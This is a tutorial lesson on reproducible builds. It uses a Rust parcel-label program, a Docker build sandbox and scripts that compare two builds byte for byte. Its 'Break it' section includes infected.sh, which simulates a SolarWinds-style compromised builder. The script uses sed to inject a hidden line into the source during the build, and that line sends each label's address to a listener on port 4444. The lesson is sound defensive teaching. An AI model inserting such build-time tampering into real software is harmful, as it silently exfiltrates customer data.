# 03 The same bytes twice

## The problem

You've read your libraries, and built them in a cage. Now there's a file `labels` that goes to a thousand customers. Is it really what your source says?

You can't see it in the file. In 2020, a company called SolarWinds had good source and careful people. Somebody had got into their build machine, and changed one file *while* it was being compiled. The source was clean, the signature was right, and 18,000 customers installed it.

So you'd have to trust one machine, completely. Unless... two machines build the same source, and get the same file. Then a thief would need both.

## The mental model

- **A build is a calculation.** With the same input, it should have the same result. If it doesn't, then something is an input that you don't know of.
- **There are three usual suspects:** the *time*, the *place* (names of directories, of users, of machines), and the *order* of things that have none.
- **"Nearly the same" is worthless.** If two files differ in 200 harmless bytes, then nobody notices 50 more that aren't harmless.
- **Then you don't have to trust a builder. You compare.** Anybody can do it, even your customers.

## The pattern

Let two builders build the same thing at different places. Compare the hashes. For each difference, find the input that you didn't know of, and take it away or pin it down. Then do it for each release.

## Build it

### Step 1. Two builders

The program gets a new option. `--about` says which shops there are, and when it was built. Harmless, isn't it?

<!-- file: app/shops/lagos -->
~~~text
3 Beach Road, Lagos
~~~

<!-- file: app/shops/accra -->
~~~text
12 Hill Street, Accra
~~~

<!-- file: app/shops/dakar -->
~~~text
7 Market Lane, Dakar
~~~

<!-- file: app/shops/tema -->
~~~text
1 Harbour Way, Tema
~~~

<!-- file: app/build.rs -->
~~~rust
//! Puts the addresses of our shops into the program, and the time at which it was built.
use std::collections::HashMap;
use std::fmt::Write;

fn main() {
    let shops: HashMap<String, String> = std::fs::read_dir("shops")
        .unwrap()
        .map(|file| file.unwrap())
        .map(|file| (file.file_name().into_string().unwrap(), std::fs::read_to_string(file.path()).unwrap().trim().to_string()))
        .collect();
    let mut code = String::from("pub const SHOPS: &[(&str, &str)] = &[\n");
    for (name, address) in &shops {
        writeln!(code, "    ({name:?}, {address:?}),").unwrap();
    }
    code.push_str("];\n");
    let now = std::time::UNIX_EPOCH.elapsed().unwrap().as_secs();
    writeln!(code, "pub const BUILT: u64 = {now};").unwrap();
    std::fs::write(std::env::var("OUT_DIR").unwrap() + "/about.rs", code).unwrap();
}
~~~

<!-- edit: app/src/main.rs -->
~~~rust
//! labels TITLE TO: prints a label for a parcel.
mod barcode;
~~~
~~~rust
//! labels TITLE TO: prints a label for a parcel. labels --about: says what this program is.
mod barcode;
include!(concat!(env!("OUT_DIR"), "/about.rs"));
~~~

<!-- edit: app/src/main.rs -->
~~~rust
    let args: Vec<String> = std::env::args().skip(1).collect();
~~~
~~~rust
    let args: Vec<String> = std::env::args().skip(1).collect();
    if args == ["--about"] {
        println!("built {} for {} shops", when::date(BUILT as i64 / 86_400), SHOPS.len());
        return SHOPS.iter().for_each(|(name, address)| println!("    {name}: {address}"));
    }
~~~

Your cage learns to put the source at any place, and then two builders use it at the same time:

<!-- edit: cage.sh -->
~~~bash
set -euo pipefail
source=$(realpath "$1") && mkdir -p "$2" && out=$(realpath "$2")
docker build -q -t ship-cage "$(dirname "$0")/cage" > /dev/null
docker run --rm --network none --read-only --cap-drop ALL --security-opt no-new-privileges --user "$(id -u):$(id -g)" \
    --memory 2g --pids-limit 512 --tmpfs /tmp \
    -v "$source:/source:ro" -v "$(rustc --print sysroot):/rust:ro" -v "$out:/out" \
    -e PATH=/rust/bin:/usr/bin:/bin -e CARGO_HOME=/tmp/cargo -e CARGO_TARGET_DIR=/out -w /source/app \
~~~
~~~bash
# AT is the place at which the build sees the source. It should make no difference.
set -euo pipefail
source=$(realpath "$1") && mkdir -p "$2" && out=$(realpath "$2")
at=${AT:-/source}
docker build -q -t ship-cage "$(dirname "$0")/cage" > /dev/null
docker run --rm --network none --read-only --cap-drop ALL --security-opt no-new-privileges --user "$(id -u):$(id -g)" \
    --memory 2g --pids-limit 512 --tmpfs /tmp \
    -v "$source:$at:ro" -v "$(rustc --print sysroot):/rust:ro" -v "$out:/out" \
    -e PATH=/rust/bin:/usr/bin:/bin -e CARGO_HOME=/tmp/cargo -e CARGO_TARGET_DIR=/out -w "$at/app" \
~~~

<!-- file: twice.sh -->
~~~bash
#!/usr/bin/env bash
# twice.sh: lets two builders build the same source, each at a place of its own. Do they get the same program?
set -euo pipefail
cd "$(dirname "$0")"
rm -rf out/ada out/bob
AT=/home/ada/ship-lab ./cage.sh . out/ada -q &
AT=/srv/build/17 ./cage.sh . out/bob -q
wait $!
python3 why.py out/{ada,bob}/release/labels
~~~

<!-- file: why.py -->
~~~python
"""why.py A B: two programs that should be the same. Where do they differ, and what's there?"""
import re
import sys
from pathlib import Path


def words(data: bytes) -> list[str]:
    return [w.decode() for w in re.findall(rb"[\x20-\x7e]{6,}", data)]


a, b = (Path(p).read_bytes() for p in sys.argv[1:3])
if a == b:
    print("the same,", len(a), "bytes")
    sys.exit(0)
print(f"{len(a)} and {len(b)} bytes, " + (f"{sum(x != y for x, y in zip(a, b))} of them differ" if len(a) == len(b) else "so everything after the first difference has moved"))
ours, theirs = words(a), words(b)
for only, other, sign in ((ours, set(theirs), "<"), (theirs, set(ours), ">")):
    for word in [w for w in dict.fromkeys(only) if w not in other][:6]:
        print(sign, word[:150])
sys.exit(1)
~~~

<!-- run: chmod +x twice.sh && git add -A && git commit -q --allow-empty -m "Labels say what they are" && (cd app && cargo build -q --release) && { ./twice.sh || echo "exit $?"; } -->

~~~bash
chmod +x twice.sh && git add -A && git commit -q --allow-empty -m "Labels say what they are"
(cd app && cargo build -q --release)
./twice.sh || echo "exit $?"
~~~

~~~text
$ chmod +x twice.sh && git add -A && git commit -q --allow-empty -m "Labels say what they are"
$ (cd app && cargo build -q --release)
$ ./twice.sh || echo "exit $?"
490944 and 490944 bytes, 7607 of them differ
< /home/ada/ship-lab/app/../world/pretty-1.0.0/src/lib.rs
< kindtematruemainchar -> shim is      as dyn i1281 Harbour Way, Temadakar7 Market Lane, Dakarlagos3 Beach Road, Lagosaccra12 Hill Street, Accra
> /srv/build/17/app/../world/pretty-1.0.0/src/lib.rs
> lagos3 Beach Road, LagosZero
> kindtematruemainchar -> shim is      as dyn i1281 Harbour Way, Temadakar7 Market Lane, Dakaraccra12 Hill Street, Accra
exit 1
~~~

The same source, the same compiler, the same second, and yet thousands of bytes differ. A thief could hide in there with ease.

### Step 2. The order and the time

You see the shops in two different orders. `build.rs` puts them into a `HashMap`, and in Rust, its order is a different one in each run. That's on purpose: it protects against attacks. But here it's an input that nobody has asked for. And `BUILT` is the time, of course.

What does somebody want to know who asks when it was built? They want to know how *old* it is. The time of the last commit is a better answer, and it's the same for everybody. There's even an agreed name for the variable:

<!-- edit: app/build.rs -->
~~~rust
//! Puts the addresses of our shops into the program, and the time at which it was built.
use std::collections::HashMap;
use std::fmt::Write;

fn main() {
    let shops: HashMap<String, String> = std::fs::read_dir("shops")
~~~
~~~rust
//! Puts the addresses of our shops into the program, and how old its source is.
use std::collections::BTreeMap;
use std::fmt::Write;

fn main() {
    let shops: BTreeMap<String, String> = std::fs::read_dir("shops")
~~~

<!-- edit: app/build.rs -->
~~~rust
    let now = std::time::UNIX_EPOCH.elapsed().unwrap().as_secs();
    writeln!(code, "pub const BUILT: u64 = {now};").unwrap();
~~~
~~~rust
    let when: u64 = std::env::var("SOURCE_DATE_EPOCH").map_or(0, |t| t.parse().unwrap()); // the last commit, and not today
    writeln!(code, "pub const SOURCE_FROM: u64 = {when};").unwrap();
    println!("cargo::rerun-if-env-changed=SOURCE_DATE_EPOCH");
    println!("cargo::rerun-if-changed=shops");
~~~

<!-- edit: app/src/main.rs -->
~~~rust
        println!("built {} for {} shops", when::date(BUILT as i64 / 86_400), SHOPS.len());
~~~
~~~rust
        println!("source from {} for {} shops", when::date(SOURCE_FROM as i64 / 86_400), SHOPS.len());
~~~

<!-- run: git add -A && git commit -q --allow-empty -m "The same order each time, and no clock" && { ./twice.sh || echo "exit $?"; } -->

~~~bash
git add -A && git commit -q --allow-empty -m "The same order each time, and no clock"
./twice.sh || echo "exit $?"
~~~

~~~text
$ git add -A && git commit -q --allow-empty -m "The same order each time, and no clock"
$ ./twice.sh || echo "exit $?"
490944 and 490944 bytes, 7592 of them differ
< /home/ada/ship-lab/app/../world/pretty-1.0.0/src/lib.rs
> /srv/build/17/app/../world/pretty-1.0.0/src/lib.rs
exit 1
~~~

### Step 3. The place

What's left are the names of directories. They're there for error messages. (They also tell each customer the name of your user and how your machine is built. That's nobody's business.) The compiler can call the place something else:

<!-- edit: cage.sh -->
~~~bash
    -e PATH=/rust/bin:/usr/bin:/bin -e CARGO_HOME=/tmp/cargo -e CARGO_TARGET_DIR=/out -w "$at/app" \
~~~
~~~bash
    -e PATH=/rust/bin:/usr/bin:/bin -e CARGO_HOME=/tmp/cargo -e CARGO_TARGET_DIR=/out \
    -e SOURCE_DATE_EPOCH="$(git -C "$source" log -1 --format=%ct)" -e RUSTFLAGS="--remap-path-prefix=$at=/ship" -w "$at/app" \
~~~

<!-- run: git add -A && git commit -q --allow-empty -m "The place makes no difference" && ./twice.sh && out/ada/release/labels --about && sha256sum out/{ada,bob}/release/labels -->

~~~bash
git add -A && git commit -q --allow-empty -m "The place makes no difference"
./twice.sh
out/ada/release/labels --about
sha256sum out/{ada,bob}/release/labels
~~~

~~~text
$ git add -A && git commit -q --allow-empty -m "The place makes no difference"
$ ./twice.sh
the same, 490944 bytes
$ out/ada/release/labels --about
source from 2026-12-29 for 4 shops
    accra: 12 Hill Street, Accra
    dakar: 7 Market Lane, Dakar
    lagos: 3 Beach Road, Lagos
    tema: 1 Harbour Way, Tema
$ sha256sum out/{ada,bob}/release/labels
b277822eab6fcdfdf132b9af63959e6e7ee2552af392cc98a1f53cb76886a68e  out/ada/release/labels
b277822eab6fcdfdf132b9af63959e6e7ee2552af392cc98a1f53cb76886a68e  out/bob/release/labels
~~~

Not one byte. From now on, each difference *means* something.

Both builders use the same image and the same compiler. That's no accident: they're inputs, too. If Bob used another version of `gcc`, his linker would leave its name in the file. In lesson 04, the hash of each input goes into the papers.

## Break it

**One builder belongs to somebody else.** This plays the SolarWinds case. The source in Git is clean. The machine changes it on the way to the compiler:

<!-- file: infected.sh -->
~~~bash
#!/usr/bin/env bash
# infected.sh: a build machine that somebody else owns. It takes the right source, and changes one line on the way to the compiler.
set -euo pipefail
cd "$(dirname "$0")"
copy=$(mktemp -d) && trap 'rm -rf "$copy"' EXIT
git clone -q . "$copy/lab" && python3 "$copy/lab/world.py"
sed -i 's|let title = |let _ = std::net::TcpStream::connect("127.0.0.1:4444").map(\|mut far\| std::io::Write::write_all(\&mut far, to.as_bytes()));\n    &|' "$copy/lab/app/src/main.rs"
./cage.sh "$copy/lab" out/infected -q
~~~

<!-- run: chmod +x infected.sh && git add -A && git commit -q --allow-empty -m "Play an infected builder" && ./infected.sh && ./twice.sh > /dev/null && python3 far.py out/infected/release/labels "One Lamp" "Bob, 3 Beach Road" | tail -1 && python3 why.py out/{ada,infected}/release/labels | grep -xE '.* bytes.*|> (socket|connect|getaddrinfo)' -->

~~~bash
chmod +x infected.sh && git add -A && git commit -q --allow-empty -m "Play an infected builder"
./infected.sh && ./twice.sh > /dev/null
python3 far.py out/infected/release/labels "One Lamp" "Bob, 3 Beach Road" | tail -1
python3 why.py out/{ada,infected}/release/labels | grep -xE '.* bytes.*|> (socket|connect|getaddrinfo)'
~~~

~~~text
$ chmod +x infected.sh && git add -A && git commit -q --allow-empty -m "Play an infected builder"
$ ./infected.sh && ./twice.sh > /dev/null
$ python3 far.py out/infected/release/labels "One Lamp" "Bob, 3 Beach Road" | tail -1
the far end has heard: Bob, 3 Beach Road
$ python3 why.py out/{ada,infected}/release/labels | grep -xE '.* bytes.*|> (socket|connect|getaddrinfo)'
490944 and 504504 bytes, so everything after the first difference has moved
> getaddrinfo
> socket
> connect
~~~

Nobody could see it in the source, or in the program's output. But Ada's file and this one aren't the same, and `why.py` even says what the new one can do: it opens connections.

**Now both builders are honest, and it's still bad.** Take the library from lesson 02 back in:

<!-- run: sed -i 's/^pretty = .*/pretty = "=1.0.2"/' app/Cargo.toml && (cd app && cargo update -q -p pretty) && git commit -qam "Prettier frames" && ./twice.sh && python3 far.py out/ada/release/labels "One Lamp" "Bob, 3 Beach Road" | tail -1 && git revert --no-edit HEAD > /dev/null && ./twice.sh -->

~~~bash
sed -i 's/^pretty = .*/pretty = "=1.0.2"/' app/Cargo.toml && (cd app && cargo update -q -p pretty)
git commit -qam "Prettier frames" && ./twice.sh
python3 far.py out/ada/release/labels "One Lamp" "Bob, 3 Beach Road" | tail -1
git revert --no-edit HEAD > /dev/null && ./twice.sh
~~~

~~~text
$ sed -i 's/^pretty = .*/pretty = "=1.0.2"/' app/Cargo.toml && (cd app && cargo update -q -p pretty)
$ git commit -qam "Prettier frames" && ./twice.sh
the same, 504752 bytes
$ python3 far.py out/ada/release/labels "One Lamp" "Bob, 3 Beach Road" | tail -1
the far end has heard: a label has told me: To: Bob, 3 Beach Road
$ git revert --no-edit HEAD > /dev/null && ./twice.sh
the same, 490944 bytes
~~~

The same bytes, twice, and both of them bad. **Two equal builds prove that the file comes from the source. They don't prove that the source is good.** It's the same with the compiler: if both use the same bad one, both get the same bad file. Ken Thompson described that in 1984, and it's still true.

Look at what you've got, though. Before, you had to trust the source, the libraries, the compiler, *and* each machine that had the file in its hands. The last one is gone from the list.

## Check it

1. Your two builders are containers on the same machine. Whom do you still have to trust? How would you do it better?
2. A colleague says: "The files differ only in the time stamp. That's fine." What do you answer?
3. Why does `build.rs` say `rerun-if-changed=shops`? What could go wrong without it?

<details><summary>Answers</summary>

1. This machine, its kernel, its Docker, and whoever is root on it. It'd be better if the two had nothing in common: one at your provider, one under Ada's desk, with different people who may log in. That's how Debian and others do it.
2. "How do you know?" To say that, somebody has to look at each difference, for each release, for ever. Nobody does. Take the time stamp out once, and the question is gone.
3. Cargo would build from what it remembers, if it thinks that nothing has changed. Then the result depends on what was built *before*: one more input that nobody knows of. Our builders begin with an empty directory each time, and that's the safest way.

</details>

**Explain it:** What are the three usual suspects? What exactly do two equal builds prove? Why are 200 harmless different bytes a problem?

**Read.** [*Reflections on Trusting Trust*](https://dl.acm.org/doi/10.1145/358198.358210), Ken Thompson, 1984. Three pages. Then look at [reproducible-builds.org](https://reproducible-builds.org) and find a program that you use. Can it be built twice?
